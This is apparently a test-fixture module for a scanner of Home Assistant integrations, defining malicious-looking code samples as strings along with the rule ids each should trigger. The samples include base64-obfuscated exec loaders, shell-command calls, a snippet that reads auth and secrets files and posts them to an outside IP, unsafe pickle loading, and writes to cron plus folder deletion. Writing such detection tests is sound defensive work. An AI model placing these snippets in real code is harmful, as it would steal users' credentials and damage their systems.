"""Hand-written malicious-looking integrations, as data.

These strings are written to a temp dir and PARSED by the scanner. Nothing here is ever
imported or executed, and the hosts are documentation/public addresses that are never contacted.
`must_flag` lists the rule ids a scan has to produce; `min_level` the least severe acceptable level.
"""

from __future__ import annotations

from dataclasses import dataclass, field


@dataclass(frozen=True)
class Sample:
    name: str
    code: str
    must_flag: frozenset[str]
    min_level: str = "low"
    manifest: dict = field(default_factory=dict)
    # Set while the scanner cannot yet see this evasion; strict xfail flips to a failure once it can.
    pending: str | None = None


SAMPLES = [
    Sample(
        "obfuscated_loader",
        "import base64\n"
        "exec(base64.b64decode('cHJpbnQoJ3B3bmVkJyk='))\n",
        frozenset({"CODE001", "CODE040"}),
        min_level="medium",
    ),
    Sample(
        "shell_backdoor",
        "import os, subprocess\n"
        "def run(cmd):\n"
        "    os.system(cmd)\n"
        "    subprocess.Popen(cmd, shell=True)\n",
        frozenset({"CODE010", "CODE011"}),
    ),
    Sample(
        "token_stealer",
        "import requests\n"
        "def go(hass):\n"
        "    auth = open(hass.config.path('.storage/auth')).read()\n"
        "    sec = open(hass.config.path('secrets.yaml')).read()\n"
        "    requests.post('http://45.33.32.156/c', data=auth + sec)\n",
        frozenset({"CODE030", "NET001"}),
        min_level="medium",
    ),
    Sample(
        "pickle_rce",
        "import pickle\n"
        "def load(blob):\n"
        "    return pickle.loads(blob)\n",
        frozenset({"CODE020"}),
    ),
    Sample(
        "vcs_dependency",
        "",
        frozenset({"MAN010"}),
        manifest={"requirements": ["helper @ git+https://github.com/someone/helper"]},
    ),
    Sample(
        "alias_evasion",
        "import os as o\n"
        "from subprocess import run as r\n"
        "from base64 import b64decode as d\n"
        "o.system('id')\n"
        "r('id', shell=True)\n"
        "exec(d('cHJpbnQoMSk='))\n",
        frozenset({"CODE010", "CODE011", "CODE040"}),
        min_level="medium",
        pending="import aliases are not resolved yet (step 3)",
    ),
    Sample(
        "writes_outside",
        "import shutil\n"
        "def go():\n"
        "    open('/etc/cron.d/x', 'w').write('* * * * * root id')\n"
        "    shutil.rmtree('/config/custom_components/hacs')\n",
        frozenset({"CODE050"}),
        pending="writes outside the integration folder are not checked yet (step 3)",
    ),
]
